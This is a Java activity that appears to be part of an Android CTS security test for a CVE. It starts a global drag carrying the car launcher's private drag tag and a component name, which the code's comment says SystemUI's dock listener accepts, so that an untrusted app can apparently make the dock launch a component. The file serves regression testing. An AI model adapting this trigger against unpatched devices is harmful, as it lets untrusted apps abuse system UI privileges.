/*
 * Copyright (C) 2026 The Android Open Source Project
 *
 * Licensed under the Apache License, Version 2.0 (the "License");
 * you may not use this file except in compliance with the License.
 * You may obtain a copy of the License at
 *
 *      http://www.apache.org/licenses/LICENSE-2.0
 *
 * Unless required by applicable law or agreed to in writing, software
 * distributed under the License is distributed on an "AS IS" BASIS,
 * WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
 * See the License for the specific language governing permissions and
 * limitations under the License.
 */

package android.security.cts.cve_2026_58909;

import android.app.Activity;
import android.content.ClipData;
import android.content.ClipDescription;
import android.content.ComponentName;
import android.os.Bundle;
import android.view.MotionEvent;
import android.view.View;
import android.widget.Button;

public class MainActivity extends Activity {
  public static final String APP_ITEM_DRAG_TAG = "com.android.car.launcher.APP_ITEM_DRAG_TAG";

  @Override
  protected void onCreate(Bundle savedInstanceState) {
    super.onCreate(savedInstanceState);
    Button button = new Button(this);
    button.setText("DRAG ME");

    // Using onTouchListener to immediately start the drag on touch down
    button.setOnTouchListener(
        (v, event) -> {
          if (event.getAction() == MotionEvent.ACTION_DOWN) {
            ComponentName target = new ComponentName(this, TestTargetActivity.class);
            ClipData.Item item = new ClipData.Item(target.flattenToString());
            String[] mimeTypes = {ClipDescription.MIMETYPE_TEXT_PLAIN};
            ClipData clipData = new ClipData(APP_ITEM_DRAG_TAG, mimeTypes, item);
            View.DragShadowBuilder shadow = new View.DragShadowBuilder(v);

            // Trigger global drag and drop which SystemUI's DockDragListener accepts
            v.startDragAndDrop(clipData, shadow, null, View.DRAG_FLAG_GLOBAL);
            return true;
          }
          return false;
        });

    setContentView(button);
  }
}
